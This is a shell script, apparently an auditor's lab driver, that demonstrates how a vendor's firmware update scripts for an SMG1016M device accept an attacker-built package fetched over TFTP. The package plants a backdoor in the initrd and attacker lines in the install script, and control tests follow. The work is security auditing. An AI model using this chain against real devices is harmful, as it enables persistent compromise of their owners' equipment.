#!/bin/sh
# Lab PoC driver (auditor-written, NOT vendor code).
# Scripts under test: the vendor's unmodified /usr/local/scripts/test_firmware and
# /usr/local/scripts/get_firmware from the initrd ext2 of smg1016m_firmware_3.20.5.4900.bin.
# Only the three NAND tools /usr/sbin/{flash_eraseall,nandwrite,nanddump} are file-backed
# stand-ins, because QEMU 'virt' has no NAND flash (test_firmware calls them by absolute path).
export PATH=/bin:/sbin:/usr/bin:/usr/sbin
sec() { echo; echo "================ $* ================"; }
stage() { rm -rf /tmp/firmware; mkdir -p /tmp/firmware; cp "$1" /tmp/firmware/firmware.tar.gz; }
mkdir -p /tmp/nand /tmp/fs /tmp/fs_upd

sec "LAB ENVIRONMENT"
echo "[lab] $(uname -srm)"
echo "[lab] sha256 of the vendor scripts under test:"
sha256sum /usr/local/scripts/test_firmware /usr/local/scripts/get_firmware
echo "[lab] running firmware version (/usr/local/version): $(cat /usr/local/version)"
echo "[lab] NAND tools replaced by stand-ins:"; ls -l /usr/sbin/flash_eraseall /usr/sbin/nandwrite /usr/sbin/nanddump
echo "[lab] $(ls -l /dev/smg1016m 2>&1)"
echo "[lab] staged update packages (sha256):"; sha256sum /lab/pkg/*.tar.gz

sec "TEST A - network delivery through the vendor downloader"
echo '$ get_firmware tftp poc_firmware.tar.gz 192.168.1.1   (attacker TFTP server = QEMU slirp host 192.168.1.1)'
echo "[lab] $(ifconfig eth0 2>&1 | head -1)"
/usr/local/scripts/get_firmware tftp poc_firmware.tar.gz 192.168.1.1
echo "[lab] get_firmware exit code: $?"

sec "TEST B - vendor test_firmware on the attacker-built package (direct)"
stage /lab/pkg/poc_firmware.tar.gz
echo "[lab] files inside the attacker package (tar -xzOf):"
tar -xzOf /tmp/firmware/firmware.tar.gz ./image/version ./image/image.hash
echo '$ test_firmware'
/usr/local/scripts/test_firmware
echo "[lab] test_firmware exit code: $?"
echo "[lab] stand-in NAND after the run (what vendor test_firmware handed to nandwrite):"
ls -l /tmp/nand
sha256sum /tmp/nand/mtd4.bin /tmp/nand/mtd5.bin
echo "[lab] application filesystem (/tmp/fs = mtdblock6 content) after 'Save Filesystem':"
ls /tmp/fs | tr '\n' ' '; echo
echo "[lab] attacker-inserted lines now present in /tmp/fs/install:"
grep -n -A2 'begin attacker-inserted' /tmp/fs/install
echo "[lab] backdoor inside the initrd image that was written to /dev/mtd5 (gunzip, then read"
echo "[lab] the ext2 blocks that hold /etc/inittab and /etc/rc.d/poc_backdoor.sh):"
gzip -dc /tmp/nand/mtd5.bin > /tmp/mtd5.ext2
echo "[lab] $(ls -l /tmp/mtd5.ext2)"
echo "[lab] gunzipped image sha256: $(sha256sum /tmp/mtd5.ext2)"
echo '[lab] $ dd if=/tmp/mtd5.ext2 bs=@@BS@@ skip=@@INITTAB_BLK@@ count=@@INITTAB_CNT@@ | grep -a P0:2345    # /etc/inittab'
dd if=/tmp/mtd5.ext2 bs=@@BS@@ skip=@@INITTAB_BLK@@ count=@@INITTAB_CNT@@ 2>/dev/null | grep -a 'P0:2345'
echo '[lab] $ dd if=/tmp/mtd5.ext2 bs=@@BS@@ skip=@@BACKDOOR_BLK@@ count=@@BACKDOOR_CNT@@ | grep -a PoC    # /etc/rc.d/poc_backdoor.sh'
dd if=/tmp/mtd5.ext2 bs=@@BS@@ skip=@@BACKDOOR_BLK@@ count=@@BACKDOOR_CNT@@ 2>/dev/null | grep -a 'PoC'
rm -f /tmp/mtd5.ext2

sec "TEST C - next boot step: rc.params runs /tmp/fs/install (vendor script + attacker lines)"
echo '$ cd /tmp/fs && timeout -t 90 sh ./install   (as rc.params does; vendor BusyBox timeout syntax)'
cd /tmp/fs && timeout -t 90 sh ./install > /tmp/install.log 2>&1
cd /
echo "[lab] install exit code: $? (124 = stopped by the lab time limit)"
head -4 /tmp/install.log
echo "[lab] marker file written by the attacker lines:"; cat /tmp/poc_marker

sec "TEST D - control: same attacker package, but the VENDOR's original image.hash"
stage /lab/pkg/poc_badhash_firmware.tar.gz
echo '$ test_firmware'
/usr/local/scripts/test_firmware
echo "[lab] test_firmware exit code: $?"

sec "TEST E - version gate: 'test_firmware backup' (the pre-check webspp runs first), package version 1.0.0 < 3.20.5"
stage /lab/pkg/poc_firmware.tar.gz
echo '$ test_firmware backup'
/usr/local/scripts/test_firmware backup
echo "[lab] test_firmware backup exit code: $?"

sec "TEST F - control: genuine vendor package"
stage /lab/pkg/vendor_firmware.tar.gz
echo '$ test_firmware'
/usr/local/scripts/test_firmware
echo "[lab] test_firmware exit code: $?"
echo "[lab] attacker lines in /tmp/fs/install after the genuine package: $(grep -c 'attacker-inserted' /tmp/fs/install)"
echo "[lab] stand-in NAND sha256 after the genuine package:"; sha256sum /tmp/nand/mtd4.bin /tmp/nand/mtd5.bin
echo
echo "[lab] END OF DRIVER"
